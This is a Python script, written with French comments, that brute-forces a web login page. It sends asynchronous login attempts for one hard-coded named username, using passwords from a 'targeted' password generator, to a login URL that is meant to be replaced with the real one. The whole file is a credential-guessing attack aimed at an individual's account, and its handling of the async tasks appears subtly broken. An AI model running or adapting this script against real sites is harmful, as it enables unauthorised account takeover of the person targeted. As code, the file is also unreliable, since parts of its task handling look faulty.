# brute_force_login.py

import aiohttp
import asyncio
from termcolor import colored
from generate_targeted_passwords import generate_targeted_passwords

# URL de la page de connexion
login_url = 'https://example.com/login'  # Remplace par l'URL réelle de la page de connexion

# Informations de connexion (nom d'utilisateur)
username = 'Felixyongbbokari'

# Fonction pour tenter de se connecter de manière asynchrone
async def attempt_login(session, password):
    payload = {'username': username, 'password': password}
    try:
        async with session.post(login_url, data=payload) as response:
            return 'success' in await response.text(), password
    except Exception as e:
        print(colored(f"Erreur lors de la tentative avec {password} : {e}", 'red'))
        return False, password

# Fonction pour gérer les résultats des threads
def process_result(future):
    success, password = future.result()
    if success:
        print(colored(f"\n\n********** Mot de passe trouvé : {password} **********\n\n", 'green', attrs=['bold']))
        exit(0)  # Arrêter le script dès qu'un mot de passe correct est trouvé
    else:
        print(colored(f"Tentative avec {password} : Échec", 'red'))

# Fonction principale pour gérer les tentatives de connexion
async def main():
    async with aiohttp.ClientSession() as session:
        tasks = []
        for password in generate_targeted_passwords():
            tasks.append(attempt_login(session, password))
            if len(tasks) >= 100:  # Limiter le nombre de tâches actives
                for task in asyncio.as_completed(tasks):
                    process_result(task)
                    tasks.remove(task)

        # Attendre la fin de toutes les tâches restantes
        for task in tasks:
            process_result(task)

# Exécuter le script
if __name__ == "__main__":
    asyncio.run(main())
